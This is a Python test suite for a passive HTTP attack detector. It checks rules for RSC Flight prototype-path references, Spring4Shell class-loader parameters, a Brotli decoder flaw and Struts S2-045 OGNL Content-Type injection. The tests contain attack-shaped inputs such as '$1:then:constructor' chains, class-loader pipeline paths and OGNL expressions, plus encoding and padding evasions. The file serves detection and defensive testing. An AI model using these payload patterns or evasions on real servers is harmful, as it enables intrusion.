        "junk_preamble_128k": dict(preamble=b"J" * 131072 + b"\r\n"),
        "random_long_boundary": dict(
            boundary=b"-" * 26 + b"0A1B2C3D4E5F6A7B"),
        "no_closing_delimiter": dict(close=False),
        "chunked": dict(chunked=True),
        "rsc_action_id_header": dict(header=b"rsc-action-id: abc"),
        "body_shape_gate_only": dict(header=b"X-Nothing: 1"),
        "header_case_varied": dict(header=b"NEXT-ACTION: 7f3abc"),
    }
    for label, kw in variants.items():
        out = run1(rsc_request([(b"0", pay)], **kw))
        check(f"HTTP-082: survives {label}", "HTTP-082" in codes(out))
    # charset evasions: the payload is not UTF-8 on the wire at all
    for label, enc, declared in (("utf_16_le", "utf-16-le", b"utf-16le"),
                                 ("utf_16_be", "utf-16-be", b"utf-16be"),
                                 ("utf_32_le", "utf-32-le", b"utf-32le"),
                                 ("utf_16_undeclared", "utf-16-le", None)):
        body = pay.decode().encode(enc)
        out = run1(rsc_request([(b"0", body)], charset=declared))
        check(f"HTTP-082: survives a {label} part", "HTTP-082" in codes(out))
    # a \u-escaped reference: the server resolves the escape, so we must
    out = run1(rsc_request([(b"0", b'["\\u00241:then:constructor"]')]))
    check("HTTP-082: resolves \\uXXXX escapes before matching",
          "HTTP-082" in codes(out))
    # junk padding must not create an inspection window
    big = b'["' + b"P" * 200000 + b'"],["$1:then:constructor"]'
    out = run1(rsc_request([(b"0", big)]))
    check("HTTP-082: no inspection window - 200 KB of junk does not hide it",
          "HTTP-082" in codes(out))


def test_http_082_reference_grammar():
    """The anchor, tested directly.

    Measured traffic does not distinguish a numeric chunk id from any
    alphanumeric tag, because no legitimate reference puts a colon straight
    after a letter tag. That makes the anchor a design decision rather than
    a measured one, so it is tested as a decision: these are the shapes it
    must accept and reject whatever traffic does.
    """
    MATCH = ['$1:then:constructor', '$0:a', '$12:a:b:c:d',
             '$1:__proto__:then', '$999:constructor:constructor']
    NO_MATCH = [
        '$1', '$0', '$W1', '$Q2', '$F1', '$K1', '$B1', '$o1', '$x1', '$@1',
        '$n123', '$NaN', '$Infinity', '$-Infinity', '$undefined', '$-0',
        # a Date: a legitimate reference whose payload CONTAINS colons. An
        # unanchored rule fires on every one of these.
        '$D2026-11-22T22:00:00.000Z', '$D1970-01-01T00:00:00.000Z',
        # a letter tag followed immediately by a colon: not a chunk path,
        # and the reason the id must be numeric.
        '$D:foo', '$F:a:b', '$ACTION_0:0', '$B1337:x',
        # user data, which Flight escapes by doubling the dollar
        '$$1:then:constructor', '$$1:a:b',
        # plain strings
        'then:constructor', '1:then:constructor', 'https://x:8443/a:b',
        '12:34:56', 'a:b:c', '', '$',
    ]
    for value in MATCH:
        check(f"HTTP-082 grammar: {value!r} is a path reference",
              bool(hw.FLIGHT_PATH_REF.match(value)))
    for value in NO_MATCH:
        check(f"HTTP-082 grammar: {value!r} is not a path reference",
              not hw.FLIGHT_PATH_REF.match(value))

    # The fallback path. A body that is not valid JSON overall must still be
    # read, or one trailing comma is an evasion - so the fallback is tested
    # on bodies the strict parse cannot handle.
    for label, text in (
            ("trailing comma", '["$1:then:constructor",]'),
            ("unterminated object", '{"a":["$1:then:constructor"]'),
            ("junk suffix", '["$1:then:constructor"]}}}'),
            ("junk prefix", 'XXXX["$1:then:constructor"]'),
            ("single quotes around the array",
             "{'k': [\"$1:then:constructor\"]}")):
        check(f"HTTP-082: the fallback reads a body with a {label}",
              len(hw.flight_path_references(text)) >= 1)
        check(f"HTTP-082: and it fires end to end with a {label}",
              "HTTP-082" in codes(run1(rsc_request([(b"0", text.encode())]))))
    # and the fallback resolves escapes too, not just the strict parse
    check("HTTP-082: the fallback resolves \\uXXXX escapes",
          len(hw.flight_path_references(
              '["\\u00241:then:constructor",]')) == 1)


def test_http_082_evidence():
    out = run1(rsc_request([(b"0", b'["$1:then:constructor","SECRETCOMMAND"]')]))
    f = [x for x in out if x.code == "HTTP-082"][0]
    ev = f.evidence
    check("HTTP-082: chunk content is never logged",
          "SECRETCOMMAND" not in repr(ev))
    check("HTTP-082: the matched path is recorded",
          ev["references"][0]["segments"] == ["then", "constructor"])
    check("HTTP-082: the chunk id is recorded",
          ev["references"][0]["chunk_id"] == "1")
    check("HTTP-082: the inherited names traversed are recorded as attributes",
          ev["traverses_inherited"] == ["constructor", "then"])
    check("HTTP-082: the gate is recorded",
          ev["gate"].startswith("action_header:next-action"))
    check("HTTP-082: the action id is recorded", ev["action_id"] == "7f3abc")
    check("HTTP-082: says attempt, not compromise",
          "not a compromise" in ev["note"])
    f2 = [x for x in run1(rsc_request([(b"0", b'["$1:then:constructor"]')],
                                      header=b"X-Nothing: 1"))
          if x.code == "HTTP-082"][0]
    check("HTTP-082: the body-shape gate is recorded when there is no header",
          f2.evidence["gate"] == "body_shape")
    out = run1(rsc_request([(b"0", RSC_CHAINS["then_constructor"])],
                           eol=b"\n", chunked=True))
    f3 = [x for x in out if x.code == "HTTP-082"][0]
    check("HTTP-082: evasion markers are recorded",
          "lf_only_line_endings" in f3.evidence["evasion_markers"]
          and "chunked_body" in f3.evidence["evasion_markers"])


def test_http_083_spring4shell():
    def q(name):
        return b"GET /app?" + name + b"=x HTTP/1.1\r\nHost: v\r\n\r\n"

    def form(name):
        body = name + b"=x&other=1"
        return (b"POST /app HTTP/1.1\r\nHost: v\r\n"
                b"Content-Type: application/x-www-form-urlencoded\r\n"
                b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n"
                + body)

    def mp(name):
        return rsc_request([(name, b"x")], header=b"X-None: 1")

    POSITIVES = [
        b"class.module.classLoader.resources.context.parent.pipeline."
        b"first.pattern",
        b"class.module.classLoader.resources.context.parent.pipeline."
        b"first.suffix",
        b"class.classLoader.resources",
        b"class.protectionDomain.codeSource",
        b"class['module']",
        b'class[\'module\']',
        b"Class.Module.ClassLoader",
        b"CLASS.MODULE.CLASSLOADER",
    ]
    NEGATIVES = [
        b"user.address.city", b"items[0].name", b"map['k']",
        b"order.lines[2].product.sku", b"class", b"classification",
        b"myClass.loader", b"product.className", b"a.b.c.d.e",
        b"class.name", b"class.simpleName", b"classLoader",
        b"theClass.module", b"subclass.module", b"name", b"id",
    ]
    for carrier, build in (("query", q), ("urlencoded", form),
                           ("multipart", mp)):
        for name in POSITIVES:
            out = run1(build(name))
            check(f"HTTP-083: {carrier} fires on {name[:34].decode()!r}",
                  "HTTP-083" in codes(out))
        for name in NEGATIVES:
            out = run1(build(name))
            check(f"HTTP-083: {carrier} silent on {name.decode()!r}",
                  "HTTP-083" not in codes(out))

    # percent-encoding is undone for the carriers that percent-encode, and
    # NOT for multipart, where a part name is literal - which is also what
    # Tomcat does with Part.getName().
    enc = b"class%2Emodule%2EclassLoader"
    check("HTTP-083: query percent-decodes the parameter name",
          "HTTP-083" in codes(run1(q(enc))))
    check("HTTP-083: urlencoded percent-decodes the parameter name",
          "HTTP-083" in codes(run1(form(enc))))
    check("HTTP-083: a multipart part name is NOT percent-decoded",
          "HTTP-083" not in codes(run1(mp(enc))))
    check("HTTP-083: '+' becomes a space in a urlencoded name",
          hw.urldecode(b"a+b") == b"a b")

    # the bracket forms, against what servers actually deliver. Measured
    # 2026-11-22: name="class['module']" is delivered by busboy AND by
    # Request.formData(); the backslash-escaped form is delivered by busboy
    # and rejected by undici; name="class["module"]" is delivered by
    # NEITHER, so being silent on it is correct rather than a gap.
    def mp_raw(disp):
        body = (b"--" + RSC_BOUNDARY + b"\r\nContent-Disposition: form-data; "
                b"name=" + disp + b"\r\n\r\nx\r\n--" + RSC_BOUNDARY
                + b"--\r\n")
        return (b"POST /app HTTP/1.1\r\nHost: v\r\nContent-Type: "
                b"multipart/form-data; boundary=" + RSC_BOUNDARY + b"\r\n"
                b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n"
                + body)
    check("HTTP-083: fires on the escaped bracket form busboy delivers",
          "HTTP-083" in codes(run1(mp_raw(b'"class[\\"module\\"]"'))))
    check("HTTP-083: silent on the bare-nested form no server delivers",
          "HTTP-083" not in codes(run1(mp_raw(b'"class["module"]"'))))

    # R2 never stands alone
    out = run1(q(b"class.name"))
    check("HTTP-083 R2: a path through class that stops short does not fire",
          "HTTP-083" not in codes(out))
    out = run1(q(b"class.classLoader.x&class.name=y"))
    f = [x for x in out if x.code == "HTTP-083"]
    check("HTTP-083 R2: recorded as an attribute when R1 fires", bool(f))

    # evidence discipline: values are where the shell lives
    body = (b"class.module.classLoader.resources.context.parent.pipeline."
            b"first.pattern=%25%7Bc2%7Di%20JSPWEBSHELLMARKER")
    raw = (b"POST /app HTTP/1.1\r\nHost: v\r\n"
           b"Content-Type: application/x-www-form-urlencoded\r\n"
           b"Content-Length: " + str(len(body)).encode() + b"\r\n\r\n" + body)
    out = run1(raw)
    f = [x for x in out if x.code == "HTTP-083"][0]
    check("HTTP-083: parameter values are never logged",
          "JSPWEBSHELLMARKER" not in repr(f.evidence))
    check("HTTP-083: the prefix runs through the LAST internal segment, so "
          "it shows the path reached the class loader",
          f.evidence["matches"][0]["matched_prefix"]
          == "class.module.classLoader")
    check("HTTP-083: the first internal segment reached is recorded",
          f.evidence["reached"] == ["module"])
    check("HTTP-083: the whole internal chain is recorded",
          f.evidence["matches"][0]["internal_chain"] == ["module",
                                                         "classloader"])
    check("HTTP-083: says attempt, never vulnerable",
          "not on the wire" in f.evidence["note"])
    check("HTTP-083: covers the CVE-2010-1622 ancestor at no extra cost",
          "CVE-2010-1622" in hw.FINDING_REGISTRY["HTTP-083"].cves)

    # the segment parser itself
    check("HTTP-083: dot nesting",
          hw.bean_property_segments(b"a.b.c") == [b"a", b"b", b"c"])
    check("HTTP-083: index brackets",
          hw.bean_property_segments(b"a[0].b") == [b"a", b"0", b"b"])
    check("HTTP-083: single-quoted bracket",
          hw.bean_property_segments(b"a['b'].c") == [b"a", b"b", b"c"])
    check("HTTP-083: double-quoted bracket",
          hw.bean_property_segments(b'a["b"]') == [b"a", b"b"])
    check("HTTP-083: a substring is not a segment",
          hw.spring_path_verdict(b"classification.module") is None)


# ===========================================================================
# Tier G: HTTP-090 Brotli block switch
# ===========================================================================
def test_http_090_arming_gate():
    """The gate must be a property of the COMPILED library, not its version.

    Measured 2026-11-22: a distro security update backported the fix into
    1.1.0 and kept the version string, so a version floor refuses to arm on
    a safe sensor; and plain "1.1.0" could be either build. The probe reads
    what the library names for error code -17, which upstream introduced in
    the fixing commit.
    """
    check("HTTP-090: the block-switch code is -17",
          hw.BROTLI_BLOCK_SWITCH_CODE == -17)
    # Whether this host's library is patched is knowable independently, so
    # the test does not have to take a refusal at face value. A refusal on
    # a library that names the block-switch code is a BUG, not a skip -
    # which is exactly how a version-floor regression escaped the bite tier
    # until this check existed.
    import ctypes as _ct
    host_patched = None
    for soname in hw.BROTLI_SONAMES:
        try:
            _lib = _ct.CDLL(soname)
        except OSError:
            continue
        _lib.BrotliDecoderErrorString.restype = _ct.c_char_p
        _lib.BrotliDecoderErrorString.argtypes = [_ct.c_int]
        host_patched = hw.brotli_patched(
            (_lib.BrotliDecoderErrorString(-17) or b"").decode("latin-1"))
        break
    try:
        probe = hw.arm_brotli()
    except hw.BrotliArmingError as exc:
        check("HTTP-090: refusing to arm is loud, not silent",
              isinstance(exc, RuntimeError))
        check("HTTP-090: it only refuses when the library really is "
              "unpatched - a refusal on a patched library is a regression, "
              "which is what a version floor would cause",
              host_patched is not True)
        print(f"note: no patched libbrotli here, HTTP-090 tests limited ({exc})")
        return
    check("HTTP-090: it armed, and the host library really is patched",
          host_patched is True)
    check("HTTP-090: armed against a patched library", probe is not None)
    # The decision, tested directly - this is what the bite tier could not
    # reach while it lived inside arm_brotli().
    check("HTTP-090: a library naming BLOCK_SWITCH is patched",
          hw.brotli_patched("_ERROR_FORMAT_BLOCK_SWITCH") is True)
    check("HTTP-090: a library answering INVALID is not",
          hw.brotli_patched("INVALID") is False)
    for answer in ("", "RESERVED", "_ERROR_FORMAT_DISTANCE",
                   "_ERROR_UNREACHABLE", "BLOCK", "SWITCH"):
        check(f"HTTP-090: {answer!r} is not evidence of the fix",
              hw.brotli_patched(answer) is False)
    # The measured point that kills a version floor: this host's library is
    # a distro backport reporting 1.1.0, below every upstream fixed version,
    # and it IS patched. On a host already running 1.2.1 the check is
    # vacuous and says so rather than pretending to have measured it.
    if probe.version < (1, 2, 1):
        check("HTTP-090: arms on a backported build whose version is below "
              "every upstream floor, which is why the version cannot gate",
              True)
    else:
        print(f"note: this host runs libbrotli {probe.version_string}, so the "
              f"backport case is not exercised here")
    name = probe.lib.BrotliDecoderErrorString(-17)
    check("HTTP-090: the armed library names the block-switch code",
          b"BLOCK_SWITCH" in (name or b""))
    check("HTTP-090: the version is recorded as an attribute",
          probe.version_string.count(".") == 2)

    # Arming must REFUSE an unpatched decoder. A missing library is a
    # refusal too, and the message has to say which test failed.
    try:
        hw.arm_brotli("/nonexistent/libbrotlidec.so.1")
        check("HTTP-090: refuses a library it cannot load", False)
    except hw.BrotliArmingError as exc:
        check("HTTP-090: refuses a library it cannot load", True)
        check("HTTP-090: the refusal explains the real test",
              "version is not the test" in str(exc))
    check("HTTP-090: disarmed means silent, not open",
          hw.check_brotli(hw.parse_message(
              b"POST / HTTP/1.1\r\nHost: v\r\nContent-Encoding: br\r\n"
              b"Content-Length: 3\r\n\r\nabc", "request"),
              b"abc", {"framing": "content-length"}, None) == [])


def test_http_090_real_streams():
    try:
        probe = hw.arm_brotli()
        import brotli as _br
    except (hw.BrotliArmingError, ImportError) as exc:
        print(f"note: HTTP-090 real-stream tests skipped ({exc})")
        return
    cfg = hw.WatchConfig(brotli=probe)

    def breq(payload, coding=b"br"):
        return (b"POST /api HTTP/1.1\r\nHost: app\r\nContent-Encoding: "
                + coding + b"\r\nContent-Length: "
                + str(len(payload)).encode() + b"\r\n\r\n" + payload)

    def bcodes(raw):
        m = hw.parse_message(raw, "request")
        return codes(hw.analyse_http1_message(m, raw, cfg=cfg))

    data = b"ragnar passive detection " * 400
    bad = 0
    for quality in range(12):
        for lgwin in (10, 16, 22, 24):
            comp = _br.compress(data, quality=quality, lgwin=lgwin)
            st = probe.decode_status(comp)
            if st["status"] != "success" or bcodes(breq(comp)):
                bad += 1
    check("HTTP-090: 48 valid streams (quality 0-11 x lgwin 10/16/22/24) "
          "decode clean and raise nothing", bad == 0)

    comp = _br.compress(data, quality=5)
    for label, payload in (("truncated to half", comp[:len(comp) // 2]),
                           ("missing last byte", comp[:-1]),
                           ("all zeroes", b"\x00" * 64),
                           ("A-padded valid stream",
                            _br.compress(b"A" * 4096, quality=1) + b"A" * 64)):
        check(f"HTTP-090: silent on {label}",
              "HTTP-090" not in bcodes(breq(payload)))
    check("HTTP-090: br anywhere in a coding list is honoured",
          probe.decode_status(comp)["status"] == "success"
          and hw.has_brotli_coding(hw.parse_message(
              breq(comp, coding=b"gzip, br"), "request")) is not None)
    check("HTTP-090: a body with no br coding is not decoded at all",
          hw.has_brotli_coding(hw.parse_message(
              breq(comp, coding=b"gzip"), "request")) is None)

    # The FP measurement: corrupt legitimate streams and count R1. This
    # measures negatives only; it is not a search for the trigger.
    import random as _rnd
    rng = _rnd.Random(20261122)
    fires = 0
    seen_errors = set()
    for _ in range(300):
        buf = bytearray(_br.compress(data, quality=rng.randrange(12)))
        for _ in range(rng.randrange(1, 4)):
            buf[rng.randrange(len(buf))] ^= 1 << rng.randrange(8)
        st = probe.decode_status(bytes(buf))
        seen_errors.add(st.get("error_name", st["status"]))
        if "HTTP-090" in bcodes(breq(bytes(buf))):
            fires += 1
    check("HTTP-090: 300 bit-flipped legitimate streams raise nothing",
          fires == 0)
    check("HTTP-090: corruption really does produce other format errors, "
          "so the silence is discrimination and not a dead rule",
          len([e for e in seen_errors if "ERROR_FORMAT" in str(e)]) >= 3)

    # bounded decode: a large body costs a fixed output buffer
    big = _br.compress(b"Z" * (8 * 1024 * 1024), quality=1)
    st = probe.decode_status(big)
    check("HTTP-090: an 8 MiB payload decodes without buffering the output",
          st["status"] == "success" and st["bytes_out"] == 8 * 1024 * 1024)
    check("HTTP-090: the output buffer is a fixed size",
          hw.BROTLI_OUT_CHUNK == 64 * 1024)


def test_http_090_fault_injection():
    """The positive. Commit 0ed4268a ships no test vector, and building the
    trigger would mean reverse-engineering it, so the error path is driven
    directly instead - and that limit is stated in the README."""
    class Stub:
        version_string = "1.2.1"
        path = "<fault-injected>"
        def decode_status(self, data, budget=2.0):
            return {"status": "error", "error_code": -17,
                    "error_name": "_ERROR_FORMAT_BLOCK_SWITCH",
                    "bytes_consumed": len(data), "bytes_out": 0}

    class OtherError(Stub):
        def decode_status(self, data, budget=2.0):
            return {"status": "error", "error_code": -3,
                    "error_name": "_ERROR_FORMAT_RESERVED",
                    "bytes_consumed": len(data), "bytes_out": 0}

    raw = (b"POST /api/u HTTP/1.1\r\nHost: app\r\nContent-Encoding: br\r\n"
           b"Content-Length: 5\r\n\r\nabcde")
    msg = hw.parse_message(raw, "request")
    out = hw.analyse_http1_message(msg, raw,
                                   cfg=hw.WatchConfig(brotli=Stub()))
    check("HTTP-090: fires when the decoder reports the block switch",
          "HTTP-090" in codes(out))
    f = [x for x in out if x.code == "HTTP-090"][0]
    check("HTTP-090: the decoder's own error name is recorded",
          f.evidence["decoder_error"] == "_ERROR_FORMAT_BLOCK_SWITCH")
    check("HTTP-090: decompressed output is never logged",
          "bytes_out" not in f.evidence and "abcde" not in repr(f.evidence))
    check("HTTP-090: a body digest is carried for IOC matching",
          f.evidence["body_digest"] == hw.redact(b"abcde"))
    check("HTTP-090: the decoder version and path are recorded",
          f.evidence["decoder_version"] == "1.2.1")
    check("HTTP-090: says attack on the wire, not compromised host",
          "not a compromised host" in f.evidence["note"])
    out = hw.analyse_http1_message(msg, raw,
                                   cfg=hw.WatchConfig(brotli=OtherError()))
    check("HTTP-090: every OTHER format error stays out of the stream",
          "HTTP-090" not in codes(out))

    # the response direction is off unless asked for
    resp = (b"HTTP/1.1 200 OK\r\nContent-Encoding: br\r\n"
            b"Content-Length: 5\r\n\r\nabcde")
    rmsg = hw.parse_message(resp, "response")
    out = hw.analyse_http1_message(rmsg, resp,
                                   cfg=hw.WatchConfig(brotli=Stub()))
    check("HTTP-090: the response direction is off by default",
          "HTTP-090" not in codes(out))
    out = hw.analyse_http1_message(
        rmsg, resp, cfg=hw.WatchConfig(brotli=Stub(),
                                       brotli_scan_responses=True))
    check("HTTP-090: the response direction fires when enabled",
          "HTTP-090" in codes(out))


# ===========================================================================
# the shared decode pipeline
# ===========================================================================
def test_decode_pipeline():
    body, complete, trunc = hw.dechunk(
        b"4\r\nWiki\r\n5\r\npedia\r\n0\r\n\r\n", 0, 1 << 20)
    check("dechunk: joins the chunks", body == b"Wikipedia")
    check("dechunk: knows it finished", complete is True and trunc is False)
    body, complete, _ = hw.dechunk(b"4\nWiki\n0\n\n", 0, 1 << 20)
    check("dechunk: tolerates bare LF as a server does", body == b"Wiki")
    body, complete, trunc = hw.dechunk(
        b"ffff\r\n" + b"A" * 65535 + b"\r\n0\r\n\r\n", 0, 1024)
    check("dechunk: stops at the cap", len(body) == 1024 and trunc is True)
    body, complete, _ = hw.dechunk(b"4\r\nWiki\r\n", 0, 1 << 20)
    check("dechunk: reports an unfinished body", complete is False)
    body, complete, _ = hw.dechunk(b"zz\r\n", 0, 1 << 20)
    check("dechunk: a bad size is not guessed at", complete is False)
    body, _, _ = hw.dechunk(b"4;ext=1\r\nWiki\r\n0\r\n\r\n", 0, 1 << 20)
    check("dechunk: chunk extensions are skipped", body == b"Wiki")

    # The Content-Length input cap. The bite tier found this untested: the
    # dechunk cap had a test and this one did not, so removing it escaped.
    big = b"B" * 50000
    raw = (b"POST / HTTP/1.1\r\nHost: v\r\nContent-Length: "
           + str(len(big)).encode() + b"\r\n\r\n" + big)
    msg = hw.parse_message(raw, "request")
    got, info = hw.request_body(msg, raw, 4096)
    check("request_body: a Content-Length body stops at the cap",
          len(got) == 4096)
    check("request_body: and says it was truncated", info["truncated"] is True)
    got, info = hw.request_body(msg, raw, 1 << 20)
    check("request_body: under the cap nothing is truncated",
          len(got) == 50000 and info["truncated"] is False)
    check("request_body: the default cap is what the README states",
          hw.WATCH_DEFAULTS.body_cap == 1024 * 1024)
    raw2 = (b"POST / HTTP/1.1\r\nHost: v\r\nContent-Encoding: br\r\n"
            b"Content-Length: 3\r\n\r\nabc")
    msg2 = hw.parse_message(raw2, "request")
    _, info2 = hw.request_body(msg2, raw2, 1 << 20)
    check("request_body: a coded body is flagged, not silently decoded",
          info2["coded"] == "br")

    # An RSC-gated body over the cap must be COUNTED, not silently passed:
    # "no reference found" and "we did not look at all of it" have to be
    # distinguishable.
    pad = b'["' + b"P" * 60000 + b'"]'
    body = (b"--" + RSC_BOUNDARY + b"\r\nContent-Disposition: form-data; "
            b'name="0"\r\n\r\n' + pad + b"\r\n--" + RSC_BOUNDARY + b"--\r\n")
    req = (b"POST /d HTTP/1.1\r\nHost: v\r\nNext-Action: 1\r\n"
           b"Content-Type: multipart/form-data; boundary=" + RSC_BOUNDARY
           + b"\r\nContent-Length: " + str(len(body)).encode() + b"\r\n\r\n"
           + body)
    w = hw.HttpWatch(cfg=hw.WatchConfig(body_cap=4096))
    out = w.feed("cap", "10.0.0.1", "10.0.0.2", 80, req, True, now=1.0)
    check("HTTP-082: a gated body over the cap raises nothing",
          "HTTP-082" not in codes(out))
    check("HTTP-082: but it is counted as only partly inspected",
          w.stats["tierf_inspect_truncated"] == 1)
    w2 = hw.HttpWatch()
    w2.feed("ok", "10.0.0.1", "10.0.0.2", 80, req, True, now=1.0)
    check("HTTP-082: a body that fits is not counted as truncated",
          w2.stats["tierf_inspect_truncated"] == 0)

    main, params = hw.parse_content_type(
        b'multipart/form-data; boundary="a;b"; charset=UTF-8')
    check("content-type: type lowercased", main == b"multipart/form-data")
    check("content-type: a quoted value may contain a semicolon",
          params[b"boundary"] == b"a;b")
    check("content-type: parameter names fold case",
          params[b"charset"] == b"UTF-8")
    main, params = hw.parse_content_type(b"TEXT/Plain ;  CharSet = utf-16le ")
    check("content-type: whitespace around '=' tolerated",
          params[b"charset"] == b"utf-16le")

    decs = hw.decode_every_way("hello".encode("utf-16-le"), b"utf-16le")
    check("charset: the declared charset is honoured",
          any(t == "hello" for _, t in decs))
    decs = hw.decode_every_way("hello".encode("utf-16-le"), None)
    check("charset: a wide encoding is tried even undeclared",
          any(t == "hello" for _, t in decs))
    decs = hw.decode_every_way(b"plain", b"x-unknown-charset")
    check("charset: an unknown charset does not lose the utf-8 decode",
          any(t == "plain" for _, t in decs))

    check("urlencoded: names only, values untouched",
          hw.urlencoded_names(b"a=1&b=2&c") == [b"a", b"b", b"c"])
    check("urlencoded: percent-decoded",
          hw.urlencoded_names(b"a%2Eb=1") == [b"a.b"])
    check("urlencoded: ';' separates too",
          hw.urlencoded_names(b"a=1;b=2") == [b"a", b"b"])

    parts, meta = hw.parse_multipart(
        b"J" * 5000 + b"\r\n--B\r\nContent-Disposition: form-data; "
        b'name="0"\r\n\r\nvalue\r\n--B--\r\n', b"B")
    check("multipart: a preamble is ignored, not treated as a window",
          len(parts) == 1 and parts[0].content == b"value")
    check("multipart: the preamble size is recorded",
          meta["preamble_bytes"] == 5002)   # 5000 junk bytes plus its CRLF
    parts, meta = hw.parse_multipart(
        b"--B\nContent-Disposition: form-data; name=\"0\"\n\nv\n--B--\n", b"B")
    check("multipart: LF-only endings parse", len(parts) == 1)
    check("multipart: LF-only is recorded", meta["lf_only"] is True)
    parts, _ = hw.parse_multipart(
        b'--B\r\nContent-Disposition: form-data; name="0"\r\n\r\na\r\n'
        b'--B\r\nContent-Disposition: form-data; name="0"\r\n\r\nb\r\n'
        b"--B--\r\n", b"B")
    check("multipart: duplicate names are kept separate, not collapsed",
          len(parts) == 2 and [p.content for p in parts] == [b"a", b"b"])
    parts, _ = hw.parse_multipart(
        b'--B\r\nCONTENT-DISPOSITION: form-data; name="0"\r\n\r\na\r\n'
        b"--B--\r\n", b"B")
    check("multipart: part header names fold case",
          len(parts) == 1 and parts[0].name == b"0")

# ===========================================================================
# HTTP-084 / HTTP-085: Apache Struts S2-045 and S2-046 (CVE-2017-5638)
# ===========================================================================
def struts_req(content_type, line=b"POST /struts/a.action HTTP/1.1",
               extra=b""):
    return line + b"\r\nHost: v\r\nContent-Type: " + content_type \
        + b"\r\n" + extra + b"\r\n"


def test_http_084_conditions():
    """The three conditions, each isolated.

    All three are set by the victim's own code, and pinned from the shipped
    source of the last vulnerable releases:
      1 Dispatcher.wrapRequest       contains("multipart/form-data"), raw
      2 FileItemIteratorImpl         !lower().startsWith("multipart/")
      3 TextParseUtil                openers {'$','%'} followed by '{'
    A rule that drops any one of them is either blind or noisy, so each is
    tested on its own as well as together.
    """
    LITERAL = b"multipart/form-data"
    check("HTTP-084: condition 1 literal is the lowercase form",
          hw.STRUTS_ROUTE_LITERAL == LITERAL)
    check("HTTP-084: condition 2 prefix is 'multipart/'",
          hw.STRUTS_FILEUPLOAD_PREFIX == b"multipart/")
    check("HTTP-084: condition 3 openers are exactly %{ and ${",
          set(hw.OGNL_OPENERS) == {b"%{", b"${"})

    # all three
    for label, ct in (
            ("canonical", b"%{(#_='multipart/form-data').(#x=1)}"),
            ("dollar", b"${(#_='multipart/form-data')}"),
            ("quoted param, grammar kept valid",
             b'text/plain; a="%{(#x=\'multipart/form-data\')}"'),
            ("literal after the opener", b"%{x}multipart/form-data"),
            ("json host type",
             b'application/json; c="${multipart/form-data}"'),
            ("literal twice",
             b"text/plain; a=%{multipart/form-datamultipart/form-data}")):
        out = run1(struts_req(ct))
        check(f"HTTP-084: fires on {label}", "HTTP-084" in codes(out))

    # condition 1 alone missing: no literal, so Struts never routes it into
    # the multipart parser and the exception never carries the payload
    for ct in (b'text/plain; note="${x}"', b"text/plain; a=%{1}",
               b'application/json; x="%{(#y=1)}"',
               b"text/plain; a=%{multipart/form_data}",
               b"text/plain; a=%{multipart/formdata}"):
        out = run1(struts_req(ct))
        check(f"HTTP-084: silent without the literal {ct[:30]!r}",
              "HTTP-084" not in codes(out))

    # condition 1 is CASE-SENSITIVE: Struts uses String.contains on the raw
    # value, so an uppercase spelling is not routed to the parser at all
    for ct in (b"Multipart/Form-Data", b"MULTIPART/FORM-DATA",
               b"multiPart/form-data", b"multipart/Form-data",
               b"MultiPart/FORM-DATA"):
        out = run1(struts_req(b"text/plain; a=%{1}" + ct))
        check(f"HTTP-084: condition 1 is case-sensitive, so {ct!r} is silent",
              "HTTP-084" not in codes(out))

    # condition 2 alone missing: it DOES start with multipart/, so
    # commons-fileupload never throws. This is the near-miss false positive
    # the whole rule depends on excluding, and the victim's code excludes it.
    for label, ct in (
            ("broken client template, dollar",
             b"multipart/form-data; boundary=${boundary}"),
            ("broken client template, percent",
             b"multipart/form-data; boundary=%{boundary}"),
            ("suffixed type with an opener",
             b"multipart/form-dataX; q=%{1}"),
            ("lowercase prefix with uppercase tail",
             b"multipart/FORM-DATA; a=%{multipart/form-data}")):
        out = run1(struts_req(ct))
        check(f"HTTP-084: silent on {label} - it starts with multipart/",
              "HTTP-084" not in codes(out))

    # condition 3 alone missing: no opener, so the message is never evaluated
    for ct in (b"text/plain; a=multipart/form-data",
               b"application/json; x=multipart/form-data",
               b"text/plain; a=$multipart/form-data",
               b"text/plain; a={multipart/form-data}",
               b"text/plain; a=%multipart/form-data"):
        out = run1(struts_req(ct))
        check(f"HTTP-084: silent without an opener {ct[:34]!r}",
              "HTTP-084" not in codes(out))


def test_http_084_real_client_corpus():
    """A real-client Content-Type corpus. None of it may fire."""
    CORPUS = [
        b"multipart/form-data; boundary=----WebKitFormBoundary7MA4YWxkTrZu0gW",
        b"multipart/form-data; boundary=--------------------------123456789",
        b"multipart/form-data; boundary=Boundary+0xAbCdEfGbOuNdArY",
        b"multipart/form-data;boundary=--------------------------abc",
        b"multipart/mixed; boundary=gc0p4Jq0M2Yt08j34c0p",
        b"application/x-www-form-urlencoded",
        b"application/x-www-form-urlencoded; charset=UTF-8",
        b"application/json", b"application/json; charset=utf-8",
        b"text/plain", b"text/plain; charset=ISO-8859-1",
        b"text/html; charset=utf-8", b"application/xml",
        b"application/soap+xml; charset=utf-8; action=\"urn:x\"",
        b"application/octet-stream", b"application/grpc",
        b"image/jpeg", b"image/png",
        b"application/vnd.api+json",
        b"application/x-amz-json-1.1",
        b"multipart/related; boundary=x; type=application/xop+xml",
        b"multipart/byteranges; boundary=THIS_STRING_SEPARATES",
    ]
    for ct in CORPUS:
        out = run1(struts_req(ct))
        check(f"HTTP-084: real-client type stays silent {ct[:40]!r}",
              "HTTP-084" not in codes(out))
    check("HTTP-084: the corpus covers more than 20 real types",
          len(CORPUS) > 20)


def test_http_084_evidence_and_headers():
    ct = b'text/plain; a="%{(#x=\'multipart/form-data\').(#cmd=\'STAGINGHOST\')}"'
    out = run1(struts_req(ct))
    f = [x for x in out if x.code == "HTTP-084"][0]
    ev = f.evidence
    check("HTTP-084: the advisory is named", ev["advisory"] == "S2-045")
    check("HTTP-084: all three conditions are recorded as having held",
          all(ev["conditions"].values()) and len(ev["conditions"]) == 3)
    check("HTTP-084: the opener seen is recorded", ev["openers"] == ["%{"])
    check("HTTP-084: the payload is NOT logged by default",
          "STAGINGHOST" not in repr(ev) and "payload" not in ev)
    check("HTTP-084: a digest is carried instead",
          ev["value_digest"] == hw.redact(ct))
    check("HTTP-084: says attempt, not vulnerable",
          "not on the wire" in ev["note"])
    msg = hw.parse_message(struts_req(ct), "request")
    opted = hw.analyse_http1_message(
        msg, b"", cfg=hw.WatchConfig(log_attack_payload=True))
    f2 = [x for x in opted if x.code == "HTTP-084"][0]
    check("HTTP-084: the payload appears only when opted in",
          "STAGINGHOST" in f2.evidence.get("payload", ""))

